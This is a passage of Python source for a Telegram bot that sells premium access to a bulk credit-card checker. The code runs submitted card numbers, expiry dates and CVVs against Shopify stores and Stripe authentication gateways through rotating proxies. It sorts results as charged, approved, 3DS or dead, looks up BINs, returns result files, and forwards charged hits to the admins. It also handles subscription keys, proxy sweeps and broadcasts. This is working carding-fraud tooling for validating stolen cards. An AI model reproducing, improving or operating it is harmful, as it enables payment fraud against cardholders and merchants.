@bot.message_handler(commands=["broadcast"])
def cmd_broadcast(msg: types.Message):
    if not guard_admin(msg): return
    src = msg.reply_to_message
    if not src:
        bot.reply_to(msg, panel("📢 Bʀᴏᴀᴅᴄᴀꜱᴛ",
            "◈ Rᴇᴘʟʏ ᴛᴏ ᴀ ᴍᴇꜱꜱᴀɢᴇ ᴡɪᴛʜ <code>/broadcast</code>")); return
    raw = src.text or src.caption or ""
    if not raw.strip():
        bot.reply_to(msg, panel("❌ Bʀᴏᴀᴅᴄᴀꜱᴛ Fᴀɪʟᴇᴅ",
            "◈ Tʜᴇ ʀᴇᴘʟɪᴇᴅ ᴍᴇꜱꜱᴀɢᴇ ʜᴀꜱ ɴᴏ ᴛᴇxᴛ.")); return
    styled = to_styled(raw)
    body   = f"<b>{styled}</b>"
    chunks = [body[i:i+4000] for i in range(0, len(body), 4000)] or [body]
    uids   = db_all_uids()
    ok = fail = 0
    for target in uids:
        try:
            for chunk in chunks:
                bot.send_message(target, chunk, parse_mode="HTML")
                time.sleep(0.03)
            ok += 1
        except:
            fail += 1
    preview = styled[:200] + ("…" if len(styled) > 200 else "")
    body_txt = (f"◈ Sᴇɴᴛ    ▸ {ok}\n◈ Fᴀɪʟᴇᴅ  ▸ {fail}\n"
                f"◈ Tᴏᴛᴀʟ    ▸ {len(uids)}\n◈ Cʜᴜɴᴋꜱ  ▸ {len(chunks)}\n"
                f"{D2}\n◈ Pʀᴇᴠɪᴇᴡ ▸ {preview}")
    bot.reply_to(msg, panel("📢 Bʀᴏᴀᴅᴄᴀꜱᴛ Dᴏɴᴇ", body_txt))

@bot.message_handler(commands=["stats","status"])
def cmd_stats(msg: types.Message):
    db_upsert_user(msg.from_user.id, msg.from_user.username)
    tu, tp, ts, tx, ta, tk, tag, tap = db_stats()
    body = (
        f"◈ Uꜱᴇʀꜱ    ▸ {tu}  (💎 {tp} ᴘʀᴇᴍɪᴜᴍ)\n"
        f"◈ Sɪᴛᴇꜱ    ▸ {ts}\n"
        f"◈ Pʀᴏxɪᴇꜱ  ▸ {tx} ᴀʟɪᴠᴇ\n"
        f"◈ Aᴘɪꜱ     ▸ {ta} ᴀʟɪᴠᴇ · {tap} ᴘᴀʀᴋᴇᴅ\n"
        f"◈ AU Gᴀᴛᴇꜱ ▸ {tag}\n"
        f"◈ Kᴇʏꜱ     ▸ {tk}\n"
        f"{D2}\n"
        f"⏱ {ist_now()}"
    )
    bot.reply_to(msg, panel("📊 Bᴏᴛ Sᴛᴀᴛꜱ", body, f"🤖 {BOT_NAME}"))

# ══════════════════════════════════════════════════════════════════════════════
# FSM — custom site
# ══════════════════════════════════════════════════════════════════════════════
@bot.message_handler(func=lambda m: _user_state.get(m.from_user.id,{}).get("awaiting_site"))
def handle_custom_site_input(msg: types.Message):
    uid  = msg.from_user.id
    url  = msg.text.strip().rstrip("/")
    if not url.startswith("http"): url = "https://" + url
    _user_state[uid]["site"]          = url
    _user_state[uid]["awaiting_site"] = False
    bot.send_message(msg.chat.id,
        panel("🌐 Pʀᴏxʏ Mᴏᴅᴇ",
              f"◈ Sɪᴛᴇ ꜱᴇᴛ ▸ <code>{url}</code>\n◈ Uꜱᴇ ᴘʀᴏxʏ?"),
        reply_markup=kb_proxy_mode())

# ══════════════════════════════════════════════════════════════════════════════
# CALLBACK
# ══════════════════════════════════════════════════════════════════════════════
@bot.callback_query_handler(func=lambda c: True)
def handle_cb(call: types.CallbackQuery):
    uid   = call.from_user.id
    uname = call.from_user.username or str(uid)
    data  = call.data
    cid   = call.message.chat.id
    mid   = call.message.message_id
    db_upsert_user(uid, uname)

    def edit(text, markup=None):
        try:
            bot.edit_message_text(text, cid, mid, reply_markup=markup, parse_mode="HTML")
        except: pass

    def answer(text="", alert=False):
        try: bot.answer_callback_query(call.id, text, show_alert=alert)
        except: pass

    if data == "noop":
        answer(); return

    # ── STOP — the fix ───────────────────────────────────────────────────────
    if data.startswith("stop_"):
        target = int(data.split("_")[1])
        if uid != target and uid not in ADMIN_IDS:
            answer("🚫 Nᴏᴛ ʏᴏᴜʀꜱ.", True); return
        ev = _bulk_stop.get(target)
        if ev and _bulk_active.get(target):
            ev.set()
            # cancel tasks
            tasks = _running_tasks.get(target, set())
            for t in list(tasks):
                try: t.cancel()
                except Exception: pass
            answer("⛔ Sᴛᴏᴘᴘɪɴɢ…")
        else:
            answer("ɴᴏ ᴀᴄᴛɪᴠᴇ ᴄʜᴇᴄᴋ.", True)
        return

    if data == "menu_main":
        body = (f"◈ Uꜱᴇʀ  ▸ @{uname}\n◈ Pʟᴀɴ  ▸ {db_plan_label(uid)}\n{D2}\n"
                f"◈ Oᴡɴᴇʀ ▸ {OWNER_TG}\n◈ Cʜᴀɴ  ▸ {OWNER_CHAN}")
        edit(panel(f"⚡ {BOT_NAME}", body, "👇 Sᴇʟᴇᴄᴛ ᴀɴ ᴏᴘᴛɪᴏɴ ʙᴇʟᴏᴡ"), kb_main(uid))

    elif data == "menu_checker":
        if not db_is_premium(uid): answer("🔒 Pʀᴇᴍɪᴜᴍ ʀᴇǫᴜɪʀᴇᴅ.", True); return
        body = (f"◈ Pʟᴀɴ  ▸ {db_plan_label(uid)}\n{D2}\n"
                f"◈ /chk cc|mm|yy|cvv  → Sʜᴏᴘɪꜰʏ\n"
                f"◈ /au  cc|mm|yy|cvv  → Sᴛʀɪᴘᴇ AUᴛʜ\n"
                f"◈ /bin 123456        → Bɪɴ Lᴏᴏᴋᴜᴘ")
        edit(panel("🔍 Cʜᴇᴄᴋᴇʀ", body), kb_checker())

    elif data == "menu_buy":
        body = (f"◈ 7 Dᴀʏꜱ   ▸ $7\n◈ 1 Mᴏɴᴛʜ  ▸ $15\n◈ 3 Mᴏɴᴛʜꜱ ▸ $35\n{D2}\n"
                f"⭐ Uɴʟɪᴍɪᴛᴇᴅ ᴄʜᴇᴄᴋꜱ\n⭐ Sʜᴏᴘɪꜰʏ + AUᴛʜ Gᴀᴛᴇ\n⭐ Pʀɪᴏʀɪᴛʏ Sᴜᴘᴘᴏʀᴛ")
        edit(panel("💎 Pʀᴇᴍɪᴜᴍ Pʟᴀɴꜱ", body, f"Cᴏɴᴛᴀᴄᴛ {OWNER_TG}"),
             types.InlineKeyboardMarkup([
                 [Btn("💎 Bᴜʏ Nᴏᴡ", style="success", url=f"https://t.me/{OWNER_TG.lstrip('@')}")],
                 [Btn("🔙 Bᴀᴄᴋ", style="danger", callback_data="menu_main")]
             ]))

    elif data == "menu_tools":
        body = ("◈ /bin 123456  ▸ Bɪɴ Lᴏᴏᴋᴜᴘ\n"
                "◈ /stats       ▸ Bᴏᴛ Sᴛᴀᴛꜱ\n"
                "◈ /redeem KEY  ▸ Rᴇᴅᴇᴇᴍ ᴋᴇʏ")
        edit(panel("🛠️ Tᴏᴏʟꜱ", body), kb_back("menu_main"))

    elif data == "menu_stats":
        tu, tp, ts, tx, ta, tk, tag, tap = db_stats()
        body = (f"◈ Uꜱᴇʀꜱ   ▸ {tu} (💎 {tp})\n◈ Sɪᴛᴇꜱ   ▸ {ts}\n"
                f"◈ Pʀᴏxɪᴇꜱ ▸ {tx}\n◈ Aᴘɪꜱ    ▸ {ta} ᴀʟɪᴠᴇ · {tap} ᴘᴀʀᴋᴇᴅ\n"
                f"◈ AU Gᴀᴛᴇ ▸ {tag}\n◈ Kᴇʏꜱ    ▸ {tk}\n{D2}\n⏱ {ist_now()}")
        edit(panel("📊 Sᴛᴀᴛꜱ", body), kb_back("menu_main"))

    elif data == "gate_shopify":
        if not db_is_premium(uid): answer("🔒 Pʀᴇᴍɪᴜᴍ.", True); return
        st = _user_state.get(uid, {})
        if not st.get("cards"):
            answer("❌ Nᴏ ᴄᴀʀᴅꜱ. Sᴇɴᴅ /chk ꜰɪʀꜱᴛ.", True); return
        _user_state[uid]["gate"] = "shopify"
        edit(panel("🛒 Sɪᴛᴇ Mᴏᴅᴇ", "◈ Cʜᴏᴏꜱᴇ ꜱɪᴛᴇ ꜱᴏᴜʀᴄᴇ:"), kb_site_mode())

    elif data == "site_bot":
        site = _next_site()
        if not site: answer("❌ Nᴏ ʙᴏᴛ ꜱɪᴛᴇꜱ. /addsite ꜰɪʀꜱᴛ.", True); return
        _user_state.setdefault(uid, {})["site"] = site
        edit(panel("🌐 Pʀᴏxʏ Mᴏᴅᴇ",
                   f"◈ Sɪᴛᴇ ▸ <code>{site.replace('https://','')}</code>\n◈ Uꜱᴇ ᴘʀᴏxʏ?"),
             kb_proxy_mode())

    elif data == "site_custom":
        _user_state.setdefault(uid, {})["awaiting_site"] = True
        edit(panel("🔗 Cᴜꜱᴛᴏᴍ Sɪᴛᴇ",
                   "◈ Sᴇɴᴅ ʏᴏᴜʀ Sʜᴏᴘɪꜰʏ ᴜʀʟ:\n◈ Eᴘ: <code>https://store.myshopify.com</code>"))

    elif data == "site_mode_back":
        edit(panel("🔍 Cʜᴇᴄᴋᴇʀ", "◈ Cʜᴏᴏꜱᴇ ɢᴀᴛᴇ:"), kb_checker())

    elif data in ("pxy_yes", "pxy_no"):
        st    = _user_state.get(uid, {})
        cards = st.get("cards", [])
        site  = st.get("site", "")
        gate  = st.get("gate", "shopify")
        if not cards: answer("❌ Sᴇꜱꜱɪᴏɴ ᴇxᴘɪʀᴇᴅ. /chk ᴀɢᴀɪɴ.", True); return
        proxy = ""
        if data == "pxy_yes":
            px = db_proxies()
            if not px: answer("⚠️ Nᴏ ᴘʀᴏxɪᴇꜱ ᴀᴠᴀɪʟᴀʙʟᴇ.", True)
            else: proxy = random.choice(px)

        if _bulk_active.get(uid):
            answer("⏳ Aʟʀᴇᴀᴅʏ ʀᴜɴɴɪɴɢ. Sᴛᴏᴘ ꜰɪʀꜱᴛ.", True); return

        edit(panel("⏳ Sᴛᴀʀᴛɪɴɢ…",
                   f"◈ Cᴀʀᴅꜱ ▸ {len(cards)}\n◈ Pʀᴏxʏ ▸ {'✅' if proxy else '🚫'}"),
             kb_stop(uid))

        # API health gate — check before run
        if gate == "shopify":
            alive, parked = asyncio.run(_health_all_apis("shopify"))
            if alive == 0:
                try:
                    bot.edit_message_text(
                        panel("❌ Nᴏ Lɪᴠᴇ APIs",
                              f"◈ Aʟʟ {parked} APIs ᴘᴀʀᴋᴇᴅ.\n"
                              f"◈ Uꜱᴇ /apihealth ᴛᴏ ʀᴇ-ᴘʀᴏʙᴇ."),
                        cid, mid, reply_markup=kb_back("menu_checker"))
                except: pass
                return

        t = threading.Thread(
            target=lambda: asyncio.run(_worker(cid, mid, uid, uname, cards, gate, site, proxy)),
            daemon=True)
        t.start()

    elif data == "adm_panel":
        if uid not in ADMIN_IDS: answer("🚫", True); return
        tu, tp, ts, tx, ta, tk, tag, tap = db_stats()
        body = (f"◈ Uꜱᴇʀꜱ ▸ {tu}  ◈ Sɪᴛᴇꜱ ▸ {ts}\n"
                f"◈ Pʀᴏxɪᴇꜱ ▸ {tx}  ◈ Aᴘɪꜱ ▸ {ta} ᴀʟɪᴠᴇ · {tap} ᴘᴀʀᴋᴇᴅ\n"
                f"◈ AU Gᴀᴛᴇꜱ ▸ {tag}")
        edit(panel("👑 Aᴅᴍɪɴ Pᴀɴᴇʟ", body), kb_admin())

    elif data == "adm_users":
        if uid not in ADMIN_IDS: answer("🚫", True); return
        rows = db_all_users()
        lines = []
        now = int(time.time())
        for r in rows:
            exp = ""
            if r["expires"]:
                rem = r["expires"] - now
                exp = f" ({rem//86400}d)" if rem > 0 else " (exp)"
            lines.append(f"◈ <code>{r['uid']}</code> @{r['username'] or '?'} [{r['plan']}{exp}]")
        edit(panel(f"👥 Uꜱᴇʀꜱ ({len(rows)})", "\n".join(lines) or "none"), kb_back("adm_panel"))

    elif data == "adm_keys":
        if uid not in ADMIN_IDS: answer("🚫", True); return
        rows = db_all_keys()
        lines = [f"◈ <code>{r['key']}</code>  {r['plan']} {r['days']}d  [{r['used']}/{r['max_users']}]"
                 for r in rows]
        edit(panel(f"🔑 Kᴇʏꜱ ({len(rows)})", "\n".join(lines) or "none"), kb_back("adm_panel"))

    elif data == "adm_proxies":
        if uid not in ADMIN_IDS: answer("🚫", True); return
        px = db_proxies()
        lines = [f"◈ <code>{p}</code>" for p in px[:20]]
        if len(px) > 20: lines.append(f"◈ …ᴀɴᴅ {len(px)-20} ᴍᴏʀᴇ")
        edit(panel(f"🌐 Pʀᴏxɪᴇꜱ ({len(px)} ᴀʟɪᴠᴇ)", "\n".join(lines) or "◈ Nᴏɴᴇ"), kb_back("adm_panel"))

    elif data == "adm_sites":
        if uid not in ADMIN_IDS: answer("🚫", True); return
        sites = db_all_sites()
        lines = [f"◈ <code>{s.replace('https://','')}</code>" for s in sites[:20]]
        if len(sites) > 20: lines.append(f"◈ …ᴀɴᴅ {len(sites)-20} ᴍᴏʀᴇ")
        edit(panel(f"🔗 Sɪᴛᴇꜱ ({len(sites)})", "\n".join(lines) or "◈ Nᴏɴᴇ"), kb_back("adm_panel"))

    elif data == "adm_apis":
        if uid not in ADMIN_IDS: answer("🚫", True); return
        rows = db_all_apis_raw("shopify")
        alive = [r for r in rows if r["alive"]]
        parked = [r for r in rows if not r["alive"]]
        lines = []
        for r in alive[:10]:
            lines.append(f"✅ <code>{r['url'].replace('https://','')}</code>")
        if len(alive) > 10: lines.append(f"◈ …+{len(alive)-10} ᴀʟɪᴠᴇ")
        if parked:
            lines.append(D2)
            for r in parked[:6]:
                lines.append(f"❌ <code>{r['url'].replace('https://','')}</code> (fails {r['fails']})")
            if len(parked) > 6: lines.append(f"◈ …+{len(parked)-6} ᴘᴀʀᴋᴇᴅ")
        body = "\n".join(lines) or "◈ Nᴏɴᴇ"
        body += f"\n{D2}\n◈ /apihealth · /delapi parked"
        edit(panel(f"📡 Aᴘɪꜱ ({len(alive)} ᴀʟɪᴠᴇ · {len(parked)} ᴘᴀʀᴋᴇᴅ)", body), kb_back("adm_panel"))

    elif data == "adm_au":
        if uid not in ADMIN_IDS: answer("🚫", True); return
        gws = db_au_gateways(False)
        if not gws:
            body = "◈ Nᴏɴᴇ\n\n◈ /addau ᴛᴏ ᴀᴅᴅ"
        else:
            lines = []
            for g in gws[:10]:
                pk_full = g["pk_key"] or "(none)"
                pk_short = pk_full[:20] + "..." if len(pk_full) > 23 else pk_full
                st = "✅" if g.get("enabled") else "❌"
                lines.append(f"{st} <code>{g['name']}</code>\n   ▸ {pk_short}")
            body = "\n".join(lines)
            if len(gws) > 10: body += f"\n\n◈ +{len(gws)-10} ᴍᴏʀᴇ"
            body += "\n\n◈ /addau · /delau · /aukeys"
        edit(panel(f"🔐 AU Gᴀᴛᴇᴡᴀʏꜱ ({len(gws)})", body), kb_back("adm_panel"))

    elif data == "adm_bc":
        if uid not in ADMIN_IDS: answer("🚫", True); return
        _user_state[uid] = {"awaiting_broadcast": True}
        edit(panel("📢 Bʀᴏᴀᴅᴄᴀꜱᴛ",
                   "◈ Rᴇᴘʟʏ ᴛᴏ ᴀɴʏ ᴍᴇꜱꜱᴀɢᴇ ᴡɪᴛʜ <code>/broadcast</code>\n"
                   "◈ Tᴇxᴛ ᴀᴜᴛᴏ-ᴄᴏɴᴠᴇʀᴛꜱ ᴛᴏ ꜱᴛʏʟᴇᴅ ʙɪɢ ꜰᴏɴᴛ"))

    elif data == "adm_health":
        if uid not in ADMIN_IDS: answer("🚫", True); return
        answer("🩺 Pʀᴏʙɪɴɢ…")
        t = threading.Thread(
            target=lambda: asyncio.run(_health_all_apis("shopify", notify_cid=cid)),
            daemon=True)
        t.start()

    elif data == "adm_sweep":
        if uid not in ADMIN_IDS: answer("🚫", True); return
        answer("🔄 Sᴡᴇᴇᴘɪɴɢ…")
        t = threading.Thread(target=lambda: asyncio.run(_sweep_proxies(cid)), daemon=True)
        t.start()

    answer()

# ══════════════════════════════════════════════════════════════════════════════
# WORKER
# ══════════════════════════════════════════════════════════════════════════════
async def _worker(cid, mid, uid, uname, cards, gate, site, proxy):
    total = len(cards)
    _bulk_active[uid] = True
    _bulk_stop[uid]   = threading.Event()
    stop_ev           = _bulk_stop[uid]
    db_session_init(uid, cid, mid)
    db_add_usage(uid, total > 1, total)

    au_gws = db_au_gateways() if gate == "au" else []
    if gate == "au" and not au_gws:
        try: bot.edit_message_text(panel("❌ Nᴏ AU Gᴀᴛᴇᴡᴀʏꜱ", "◈ /addau ꜰɪʀꜱᴛ"), cid, mid)
        except: pass
        _bulk_active[uid] = False
        return

    if gate == "shopify" and not db_apis("shopify", alive_only=True):
        try:
            bot.edit_message_text(panel("❌ Nᴏ Lɪᴠᴇ APIs",
                                        f"◈ Uꜱᴇ /apihealth ᴛᴏ ʀᴇ-ᴘʀᴏʙᴇ."),
                                  cid, mid, reply_markup=kb_back("menu_checker"))
        except: pass
        _bulk_active[uid] = False
        return

    charged_r, approved_r, threeds_r, dead_r, error_r = [], [], [], [], []
    last_cc = last_resp = "—"
    last_site = site or (au_gws[0]["ajax_url"] if au_gws else "—")
    dashboard_gate = "AUTH" if gate == "au" else "SHOPIFY"

    sem = asyncio.Semaphore(MAX_THREADS)

    def _safe_edit(text, markup=None):
        try:
            bot.edit_message_text(text, cid, mid, reply_markup=markup, parse_mode="HTML")
        except: pass

    task_set = set()
    _running_tasks[uid] = task_set

    async def _one(card, idx):
        if stop_ev.is_set(): return
        try:
            if gate == "au":
                async with sem:
                    if stop_ev.is_set(): return
                    res = await asyncio.to_thread(
                        check_stripe_auth_sync, card, au_gws, proxy, stop_ev)
                kind = classify_au(res)
                resp = res.get("Response", "?")
                card_site = res.get("Gateway", "Stripe Auth")
            else:
                card_site = _next_site() or site
                async with sem:
                    if stop_ev.is_set(): return
                    res = await call_shopify(card, card_site, proxy, stop=stop_ev)
                kind = classify(res)
                resp = res.get("Response", "?")

            if stop_ev.is_set(): return

            num = card.split("|")[0]
            bin_info = ""
            if kind in ("charged", "approved", "threeds"):
                bin_info = await _lookup_bin(num[:6])

            last_cc   = card
            last_resp = resp
            last_site = card_site

            if kind == "charged":
                db_session_tick(uid, "charged")
                charged_r.append(f"{card} | {card_site} | {resp} | {bin_info}")
            elif kind == "approved":
                db_session_tick(uid, "approved")
                approved_r.append(f"{card} | {card_site} | {resp} | {bin_info}")
            elif kind == "threeds":
                db_session_tick(uid, "threeds")
                threeds_r.append(f"{card} | {card_site} | {resp}")
            elif kind == "error":
                db_session_tick(uid, "errors")
                error_r.append(f"{card} | {resp}")
            else:
                db_session_tick(uid, "dead")
                dead_r.append(f"{card} | {resp}")

            s = db_session_get(uid)
            if s and (idx % 5 == 0 or kind in ("charged", "approved", "threeds")):
                _safe_edit(build_dashboard(uname, uid, total, idx+1, s,
                                           last_cc, last_resp, last_site,
                                           gate=dashboard_gate), kb_stop(uid))

            if kind in ("charged", "approved"):
                hit = build_hit(uname, uid, card, res, kind, bin_info,
                                gate="Stripe Auth" if gate == "au" else "Shopify")
                try: bot.send_message(cid, hit, parse_mode="HTML")
                except: pass
                if kind == "charged" and gate == "shopify":
                    for aid in ADMIN_IDS:
                        if aid != uid:
                            try: bot.send_message(aid, hit, parse_mode="HTML")
                            except: pass
        except asyncio.CancelledError:
            return
        except Exception as e:
            log.warning(f"worker task err: {e}")

    tasks = []
    for i, c in enumerate(cards):
        t = asyncio.create_task(_one(c, i))
        task_set.add(t)
        tasks.append(t)

    try:
        await asyncio.gather(*tasks, return_exceptions=True)
    except asyncio.CancelledError:
        for t in tasks:
            try: t.cancel()
            except: pass

    stopped = stop_ev.is_set()
    _bulk_active[uid] = False
    db_session_close(uid)
    _running_tasks.pop(uid, None)

    s = db_session_get(uid)
    checked = s["checked"] if s else 0
    if s:
        _safe_edit(build_dashboard(uname, uid, total, checked, s,
                                   last_cc, last_resp, last_site,
                                   gate=dashboard_gate), kb_done())

    # always send results doc if we actually ran more than one
    if checked > 1:
        txt = build_results_file(
            uname, uid, total, s["start_ts"] if s else int(time.time()),
            charged_r, approved_r, threeds_r, dead_r, error_r,
            gate="Stripe Auth" if gate == "au" else "Shopify")
        if stopped:
            txt = f"--- STOPPED BY USER ({checked}/{total} checked) ---\n\n" + txt
        fname = f"results_{gate}_{datetime.now(IST).strftime('%Y%m%d_%H%M%S')}.txt"
        try:
            bot.send_document(cid, io.BytesIO(txt.encode()), visible_file_name=fname,
                              caption=panel("📄 Rᴇꜱᴜʟᴛꜱ",
                                            f"◈ Tᴏᴛᴀʟ    ▸ {total}\n"
                                            f"◈ Cʜᴇᴄᴋᴇᴅ  ▸ {checked}\n"
                                            f"◈ Cʜᴀʀɢᴇᴅ  ▸ {len(charged_r)}\n"
                                            f"◈ Aᴘᴘʀᴏᴠᴇᴅ ▸ {len(approved_r)}\n"
                                            f"◈ 3Dꜱ       ▸ {len(threeds_r)}\n"
                                            f"◈ Dᴇᴀᴅ      ▸ {len(dead_r)}"),
                              parse_mode="HTML")
        except Exception as e: log.warning(f"results send: {e}")

    _bulk_stop.pop(uid, None)

# ══════════════════════════════════════════════════════════════════════════════
# PROXY SWEEP (5-pass confirm)
# ══════════════════════════════════════════════════════════════════════════════
async def _sweep_proxies(notify_cid: int = 0):
    all_px = db_all_proxies_raw()
    if not all_px:
        if notify_cid:
            try: bot.send_message(notify_cid, panel("⚠️ Sᴡᴇᴇᴘ", "◈ Nᴏ ᴘʀᴏxɪᴇꜱ ꜰᴏᴜɴᴅ."))
            except: pass
        return
    sem = asyncio.Semaphore(15)
    async def _one(row):
        async with sem:
            alive = await _probe_proxy(row["proxy"])
            db_mark_proxy(row["proxy"], alive)
            return alive
    results = await asyncio.gather(*[_one(r) for r in all_px], return_exceptions=True)
    alive   = sum(1 for r in results if r is True)
    deleted = db_del_dead_proxies()
    msg     = panel("🔄 Pʀᴏxʏ Sᴡᴇᴇᴘ Dᴏɴᴇ",
                    f"◈ Aʟɪᴠᴇ   ▸ {alive}\n◈ Dᴇᴀᴅ    ▸ {len(results)-alive}\n"
                    f"◈ Dᴇʟᴇᴛᴇᴅ ▸ {deleted}\n"
                    f"◈ Pᴀꜱꜱᴇꜱ  ▸ {PROXY_PROBE_PASSES}\n"
                    f"⏱ {ist_now()}")
    for aid in ADMIN_IDS:
        try: bot.send_message(aid, msg, parse_mode="HTML")
        except: pass

def _sweep_loop():
    while True:
        time.sleep(PROXY_SWEEP_SECS)
        try: asyncio.run(_sweep_proxies())
        except Exception as e: log.warning(f"sweep err: {e}")

# ══════════════════════════════════════════════════════════════════════════════
# MAIN
# ══════════════════════════════════════════════════════════════════════════════
def main():
    if BOT_TOKEN == "YOUR_BOT_TOKEN":
        print("Set BOT_TOKEN env var"); return
    threading.Thread(target=_sweep_loop, daemon=True).start()
    threading.Thread(target=_health_loop, daemon=True).start()
    # initial api health
    try: asyncio.run(_health_all_apis("shopify"))
    except Exception as e: log.warning(f"init health: {e}")
    log.info(f"{BOT_NAME} polling — {len(db_apis('shopify'))} APIs | "
             f"{len(db_all_sites())} sites | {len(db_au_gateways())} AU gates")
    bot.infinity_polling(allowed_updates=telebot.util.update_types,
                         skip_pending=True, timeout=60)

if __name__ == "__main__":
    main()